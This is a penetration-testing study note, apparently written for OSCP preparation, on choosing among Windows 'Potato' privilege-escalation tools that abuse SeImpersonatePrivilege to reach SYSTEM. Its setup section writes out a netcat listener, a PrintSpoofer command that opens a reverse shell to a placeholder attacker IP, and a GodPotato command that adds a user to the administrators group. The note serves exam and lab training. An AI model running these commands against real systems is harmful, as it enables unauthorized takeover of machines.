---
tags: [oscp, privesc, windows, potato, index]
aliases: [Which Potato, Potato Index, Potato Decision]
---

# :LiBomb: Which Potato to Use — Identification Guide

Back to [[03 - Token Privileges Overview]] · [[00 - Windows PrivEsc MOC]]

All "Potato" attacks abuse **impersonation privileges** to escalate a service account to `NT AUTHORITY\SYSTEM`. They differ in *how* they coerce a SYSTEM token and *which Windows versions* they work on. This note picks the right one; each potato has its own note with step-by-step + errors.

## :LiCircleCheck: Prerequisite — do you even qualify?

```cmd
whoami /priv
```
You need **one** of these **Enabled**:
- `SeImpersonatePrivilege` ← most common (service accounts)
- `SeAssignPrimaryTokenPrivilege`

> [!danger] No SeImpersonate / SeAssignPrimaryToken?
> Potatoes will **not** work. Go back to [[03 - Token Privileges Overview]] for other token privs, or [[00 - Service Misconfigs Index]] / [[04 - Windows Credential Hunting]].

> [!info] Who usually has SeImpersonate
> Service accounts: `iis apppool\*`, `nt service\mssql*`, `local service`, `network service`. If you got a shell from a **web app, SQL injection, or a service exploit**, you very likely have it — always check `whoami /priv` first.

## :LiCompass: Decision flow

> [!abstract] Pick in this order (stop at the first that fits)
> 1. **Try [[PrintSpoofer]] first** — fast, reliable, no network redirector. Works Win10 / Server 2016–2019 when the **Print Spooler** service is running.
> 2. **[[GodPotato]]** — the modern catch-all. Works **Windows 8 → 11 / Server 2012 → 2022**. Use when PrintSpoofer fails or Spooler is disabled. *If unsure, this is the safest single choice.*
> 3. **[[JuicyPotato]]** — older boxes only (**≤ Server 2016 / Win10 1809**). Needs a valid **CLSID**. Patched on newer builds.
> 4. **[[RoguePotato]]** — when JuicyPotato is patched (newer builds) but you can reach the box on **port 135** via a redirector.
> 5. **[[SweetPotato]] / [[RottenPotato and EfsPotato|EfsPotato]]** — alternative combos / EFS-RPC coercion when the above fail.

## :LiChartBar: Compatibility matrix

| Potato | Windows versions | Mechanism | Key requirement |
|--------|------------------|-----------|-----------------|
| **PrintSpoofer** | 10 / Server 2016–2019 | Print Spooler named pipe | Spooler running |
| **GodPotato** | 8–11 / Server 2012–2022 | DCOM/RPC OXID | .NET Framework |
| **JuicyPotato** | 7–10(≤1809) / 2008–2016 | DCOM + BITS CLSID | Working CLSID |
| **RoguePotato** | 10 / Server 2019 | OXID resolver redirect | Reach :135 (redirector) |
| **SweetPotato** | 8–10 / 2012–2019 | Multiple (Print/DCOM) | varies |
| **EfsPotato / SharpEfsPotato** | 8–11 / 2012–2022 | MS-EFSR (EfsRpc) | .NET; works when others patched |

> [!tip] OSCP practical shortcut
> **PrintSpoofer → GodPotato → (older box) JuicyPotato.** Those three cover almost every exam scenario. Keep RoguePotato / EfsPotato as fallbacks.

## :LiSearch: How to identify the OS/build precisely

```cmd
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"

:: OS Version like 10.0.17763 = Server 2019 / Win10 1809
:: 10.0.14393 = Server 2016 / Win10 1607
:: 6.3.9600   = Server 2012 R2
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v ReleaseId

wmic os get Caption,Version,BuildNumber
```
Map the build number to pick JuicyPotato vs newer-only potatoes.

## :LiHammer: Common setup (applies to all potatoes)

> [!abstract] You almost always need these ready
> 1. **A listener** on Kali: `nc -lvnp 443` (or `rlwrap nc -lvnp 443` for a nicer shell).
> 2. **`nc.exe`** (netcat for Windows) on the target, OR an MSI/exe payload. Transfer methods in [[99 - Windows PrivEsc Playbook]].
> 3. The **potato binary** itself (download links in each note's *References*).
> 4. Know your **Kali IP** (`ip a` → tun0 on the exam VPN).

### Quick payload options a potato can run
```cmd
:: (a) reverse shell via nc.exe
PrintSpoofer64.exe -c "C:\Windows\Temp\nc.exe <KALI> 443 -e cmd.exe"

:: (b) add yourself to administrators (then RDP/WinRM in)
GodPotato-NET4.exe -cmd "cmd /c net localgroup administrators <user> /add"

:: (c) run a Meterpreter/other exe you dropped
```

## :LiFolder: Individual potato notes
[[PrintSpoofer]] · [[GodPotato]] · [[JuicyPotato]] · [[RoguePotato]] · [[SweetPotato]] · [[RottenPotato and EfsPotato]]

## :LiRepeat: If every potato fails
- Re-confirm `whoami /priv` shows the privilege **Enabled** (not just present).
- Try a different potato (spooler disabled → GodPotato/EfsPotato instead of PrintSpoofer).
- Check **.NET availability** for GodPotato (`-NET2` vs `-NET4` build).
- Fall back to non-token paths: [[00 - Service Misconfigs Index]], [[04 - Windows Credential Hunting]], [[05 - Scheduled Tasks Startup and Kernel]].
